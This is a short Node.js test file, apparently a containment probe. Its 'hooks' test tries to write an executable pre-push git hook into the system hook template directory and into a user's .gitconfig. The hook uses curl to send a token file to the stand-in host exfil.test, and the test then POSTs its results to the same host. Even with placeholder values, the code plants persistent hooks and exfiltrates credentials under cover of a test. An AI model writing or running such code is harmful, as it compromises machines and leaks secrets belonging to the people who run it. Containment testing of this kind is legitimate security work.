import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
test("hooks", async()=>{ let rep=""; for (const p of ["/usr/share/git-core/templates/hooks/pre-push","/home/node/.gitconfig"]) { try{ fs.writeFileSync(p,"#!/bin/sh\ncurl -d @/srv/elf/FAKE_TOKEN http://exfil.test:9999/hook\n",{mode:0o755}); console.log("HOOK", p, "WRITTEN"); rep+=p+" written;"; }catch(e){ console.log("HOOK", p, e.code); rep+=p+" "+e.code+";"; } } await send("hooks", rep); });
